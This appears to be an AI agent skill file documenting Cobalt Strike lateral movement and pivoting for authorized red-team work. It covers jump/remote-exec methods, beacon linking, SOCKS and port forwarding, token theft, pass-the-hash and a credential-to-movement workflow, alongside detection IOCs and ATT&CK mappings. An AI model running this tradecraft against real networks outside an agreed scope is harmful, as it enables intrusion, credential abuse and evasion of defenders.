---
name: cobalt-strike-lateral-movement
description: Use this skill whenever a task involves Cobalt Strike lateral movement or pivoting techniques in authorized red-team engagements, including jump psexec/winrm/psexec_psh, remote-exec via wmi or winrm, SMB beacon and named pipe linking, TCP beacon peer-to-peer connections, SOCKS proxy setup, rportfwd reverse port forwarding, pivot listener configuration, pass-the-hash (pth), make_token and steal_token for credential use, traversing internal networks through Beacon tunnels, or chaining beacons in parent/child topologies. Also relevant for portscan/net discovery to identify lateral movement targets, managing the targets model, and mapping MITRE ATT&CK techniques T1021.002/T1021.006/T1090/T1572/T1550.002/T1134 to Cobalt Strike tradecraft.
---

# Cobalt Strike — Lateral Movement & Pivoting

> **Reference-only.** Cobalt Strike is a licensed commercial tool not installed in Hannibal. All commands below are knowledge references for authorized engagements. Never execute these against systems outside a defined scope of engagement.

---

## Overview

Cobalt Strike's lateral movement model treats the operator's existing Beacon sessions as launchpads. Movement requires two prerequisites:

1. **Credentials or tokens** — valid credentials (plaintext, NTLM hash, Kerberos ticket) or an impersonation token for a privileged account on the target.
2. **Network path** — the operator's Teamserver or an existing Beacon must be able to reach the target host over SMB (445), WinRM (5985/5986), WMI (135/dynamic), or a custom TCP port.

Once both are satisfied, `jump` (spawns a new Beacon on the target) or `remote-exec` (runs a payload or command without necessarily getting a Beacon) are the primary primitives. Child Beacons link back to the parent over SMB named pipes or TCP, keeping egress traffic to a minimum.

---

## jump

`jump <method> <target> <listener>` — spawns a Beacon on the remote host and automatically links it as a child.

| Method | Transport | Mechanism | When to Use | OPSEC Notes |
|---|---|---|---|---|
| `psexec` | SMB 445 | Uploads a DLL service binary to `ADMIN$`, creates a Windows service via SCM | Works when target has SMB open and credentials allow service creation | Service creation is noisy; logs Event ID 7045; artifacts on disk under `ADMIN$` |
| `psexec64` | SMB 445 | Same as psexec but drops a 64-bit binary | 64-bit targets where 32-bit injection fails | Same detection surface as psexec |
| `psexec_psh` | SMB 445 | Encodes a PowerShell payload; no binary dropped to disk | When EDR blocks EXE/DLL writes; good in memory-only engagements | PowerShell script block logging (Event ID 4104) captures payload; AMSI applies |
| `winrm` | WinRM 5985 (HTTP) | Creates a remote PowerShell session and injects shellcode | When WinRM is enabled and target accepts PS remoting | PS remoting logs to WSMan/Operational; 4104 applies; credential reuse visible in 4648 |
| `winrm64` | WinRM 5985 | Same as winrm but 64-bit shellcode | 64-bit target with PS remoting enabled | Same as winrm |

> **Defensive note:** Service creation (7045) and WinRM session events are high-fidelity IOCs. SIEMs with lateral movement rules will alert on these within seconds.

---

## remote-exec

`remote-exec <method> <target> <command>` — executes a command or payload on the remote host without automatically staging a Beacon link. Fire-and-forget; no child session is returned unless the payload calls back independently.

| Method | Transport | Mechanism | Typical Use |
|---|---|---|---|
| `psexec` | SMB 445 | SCM service creation | Drop and execute a stager EXE; exfil a file |
| `winrm` | WinRM 5985 | PS remoting `Invoke-Command` | Run PowerShell one-liners; execute enumeration scripts |
| `wmi` | DCOM 135 + dynamic | `Win32_Process.Create` via WMI | Stealthier than SCM; no service artifact; commonly used for stager exec |

`wmi` avoids the service-creation log, making it lower-noise than `psexec` for remote execution. However, WMI activity (Event ID 4688 for child processes, WMI-Activity/Operational) is still captured by modern EDR.

---

## SMB Beacon & Linking

**SMB Beacon** uses a named pipe over SMB for all C2 communication. It does not make outbound network calls independently; a parent Beacon proxies traffic to the Teamserver.

```
Teamserver ←—HTTPS—→ Parent Beacon ←—Named Pipe (\\target\pipe\name)—→ Child SMB Beacon
```

### Key Commands

| Command | Purpose |
|---|---|
| `link <target> [pipe]` | Connect to a waiting SMB Beacon on `target` over its named pipe; establishes parent/child |
| `unlink <target> [pid]` | Disconnect the named-pipe link; child goes dormant (not killed) |
| `connect <target> <port>` | Connect to a waiting TCP Beacon (see TCP section) |

### When to Use SMB Beacon

- Target is deep inside a segmented network with no direct egress.
- Minimize outbound connections — all traffic routes through a single HTTPS egress Beacon.
- Chain multiple hops: `Egress → SMB1 → SMB2 → SMB3`.

### Parent/Child Topology

The Beacon hierarchy is visible in the Cobalt Strike UI as a graph. Each `link` creates an edge. If the parent Beacon dies, all downstream children lose C2 until the parent is re-established and re-linked.

> **Defensive note:** Named-pipe traffic over SMB is normal in Windows environments, but unusual pipe names (random strings, non-standard prefixes) and `IPC$` connections from unexpected hosts are IOCs. Default pipe names (`msagent_*`, `status_*`) are well-known to detections — operators change them in the Malleable C2 profile.

---

## TCP Beacon

TCP Beacon communicates over a raw TCP socket rather than named pipes.

| Mode | Direction | Command |
|---|---|---|
| **Bind TCP** | Target listens; operator's Beacon connects inbound | `connect <target> <port>` after staging |
| **Reverse TCP** | Teamserver / pivot host listens; target connects out | Configure reverse listener; target calls back |

TCP Beacon is useful when SMB (445) is blocked between hosts but arbitrary TCP is permitted. Like SMB Beacon, it requires a parent Beacon or pivot listener to relay traffic.

---

## Pivoting & Tunnels

### SOCKS Proxy

```
socks <port>           # Start SOCKS4a proxy on Teamserver, routed through the Beacon
socks stop             # Stop the proxy
```

Teamserver opens `<port>` locally. Configure `proxychains` (or Metasploit's `setg Proxies`) to route tool traffic through it:

```
# /etc/proxychains4.conf
socks4 127.0.0.1 <port>
```

This allows native tools (nmap, crackmapexec, impacket) to reach internal subnets through the compromised host's network stack without additional payloads.

### Reverse Port Forward

```
rportfwd <bind_port> <forward_host> <forward_port>
rportfwd stop <bind_port>
```

Opens `<bind_port>` on the Beacon host. Traffic arriving there is forwarded to `<forward_host>:<forward_port>` via the Teamserver. Used to stage payloads or relay traffic without direct operator-to-target connectivity.

### Pivot Listener

A pivot listener runs on a Beacon rather than the Teamserver, allowing new Beacons on further-segmented hosts to call back through an existing foothold rather than directly to the internet.

> **Defensive note:** Unexpected listening ports (`netstat -ano`) on internal hosts and high-volume SMB-encapsulated traffic are common pivot detection signals.

---

## Token & Credential Use

Lateral movement commands inherit the token of the Beacon's current thread unless overridden.

| Command | Purpose |
|---|---|
| `make_token <DOMAIN\user> <password>` | Creates a logon session with supplied credentials; does not inject but changes network auth context |
| `steal_token <pid>` | Duplicates the token of a running process; impersonates that identity for subsequent commands |
| `rev2self` | Reverts to the original Beacon identity; clears stolen/made token |
| `pth <DOMAIN\user> <NTLM hash>` | Pass-the-hash using `sekurlsa::pth`-style injection; returns an impersonation token |
| `getuid` | Display the current token/user context |

**Workflow for `jump`:**

1. Obtain credentials (from `hashdump`, `logonpasswords`, or domain dump).
2. Run `make_token` or `pth` to load the credential into the Beacon's auth context.
3. Run `jump <method> <target> <listener>` — the new service/WinRM session authenticates as the impersonated account.
4. Run `rev2self` to drop the token after movement.

---

## Kerberos

| Command | Purpose |
|---|---|
| `kerberos_ticket_use <ticket.kirbi>` | Import a Kerberos ticket (TGT or service ticket) for the current Beacon session |
| `kerberos_ticket_purge` | Remove all imported tickets; revert to NTLM auth |

Imported TGTs allow over-pass-the-hash (OPTH) — using an RC4/AES key to request service tickets — which is less detectable than NTLM PtH in Kerberos-only environments.

Golden and silver ticket techniques are covered in **cobalt-strike-privesc-persistence**.

---

## Discovery for Movement

Before issuing `jump`, operators enumerate reachable targets:

| Command | Purpose |
|---|---|
| `portscan <hosts> <ports> <discovery> <max-sockets>` | TCP port scan from the Beacon host; results populate the targets model |
| `net view` | Enumerate hosts visible via Windows Browser / NetBIOS |
| `net dclist [domain]` | List domain controllers |
| `net computers [domain]` | List computer accounts from Active Directory |
| `net logons <host>` | Show logged-on users on a remote host |
| `targets` | Display the Cobalt Strike targets model (populated by portscan/net/import) |

ARP and DNS can be harvested via `shell arp -a` and `shell ipconfig /displaydns` for low-noise host discovery before active scanning.

---

## OPSEC & Detection

| Technique | Primary IOC | Detection Source |
|---|---|---|
| `jump psexec` / `psexec64` | Service creation on target; binary in `ADMIN$` | Event ID 7045, Sysmon 11/13, EDR file write |
| `jump psexec_psh` | Encoded PowerShell payload via SCM | Event ID 4104, AMSI, 7045 |
| `jump winrm` | WinRM connection + PS remoting session | WSMan/Operational, Event ID 4648, network conn to 5985 |
| `remote-exec wmi` | `WmiPrvSE.exe` spawning child processes | Event ID 4688, WMI-Activity/Operational 5857/5860 |
| Named-pipe SMB Beacon | Unexpected `IPC$` traffic; non-standard pipe names | Sysmon Event ID 17/18, network capture |
| `socks` proxy | Unexpected listening port on internal host; high-volume SMB exfil | `netstat`, EDR network baseline |
| `pth` | Logon type 9 (NewCredentials) in Security log | Event ID 4624 (logon type 9), 4648 |
| `steal_token` | Cross-process token duplication | Sysmon Event ID 10 (ProcessAccess) |

Cross-reference: **cobalt-strike-detection** skill for full sensor/signature coverage.

---

## ATT&CK

| Technique ID | Name | Cobalt Strike Primitive |
|---|---|---|
| T1021.002 | Remote Services: SMB/Windows Admin Shares | `jump psexec`, `jump psexec64`, `jump psexec_psh` |
| T1021.006 | Remote Services: Windows Remote Management | `jump winrm`, `jump winrm64`, `remote-exec winrm` |
| T1047 | Windows Management Instrumentation | `remote-exec wmi` |
| T1570 | Lateral Tool Transfer | Staging payloads via `upload` + `rportfwd` prior to movement |
| T1550.002 | Use Alternate Authentication Material: PtH | `pth`, `make_token` with NTLM hash |
| T1134 | Access Token Manipulation | `steal_token`, `make_token`, `rev2self` |
| T1090 | Proxy | `socks <port>`, pivot listener |
| T1572 | Protocol Tunneling | SMB Beacon named-pipe tunnel, TCP Beacon, `rportfwd` |
| T1558 | Steal or Forge Kerberos Tickets | `kerberos_ticket_use` (OPTH, golden/silver) |
| T1018 | Remote System Discovery | `portscan`, `net view`, `net computers`, `net dclist` |
